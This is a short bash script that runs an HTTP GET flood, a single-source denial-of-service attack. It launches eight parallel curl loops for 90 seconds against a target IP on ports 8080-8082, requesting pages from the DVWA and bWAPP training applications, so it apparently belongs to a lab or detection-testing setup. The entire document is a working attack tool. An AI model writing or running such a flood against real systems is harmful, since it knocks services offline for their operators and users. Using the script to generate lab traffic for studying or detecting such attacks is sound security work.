#!/usr/bin/env bash
# HTTP GET flood (single source DoS)
TARGET="${1:-192.0.2.141}"
DURATION=90
END=$(( $(date +%s) + DURATION ))

PATHS=("/" "/index.php" "/dvwa/login.php" "/bWAPP/login.php"
       "/dvwa/vulnerabilities/sqli/" "/search.php?q=test"
       "/dvwa/setup.php" "/bWAPP/portal.php")

echo "[DoS] HTTP flood → $TARGET | ${DURATION}s"

# Launch 8 parallel curl loops
for w in $(seq 1 8); do
    (
        while [ $(date +%s) -lt $END ]; do
            PATH_IDX=$(( RANDOM % ${#PATHS[@]} ))
            curl -sf --connect-timeout 1 --max-time 2 \
                 "http://${TARGET}:808$(( RANDOM % 3 ))${PATHS[$PATH_IDX]}" \
                 -o /dev/null 2>/dev/null || true
        done
    ) &
done

wait
echo "[DoS] HTTP flood complete"
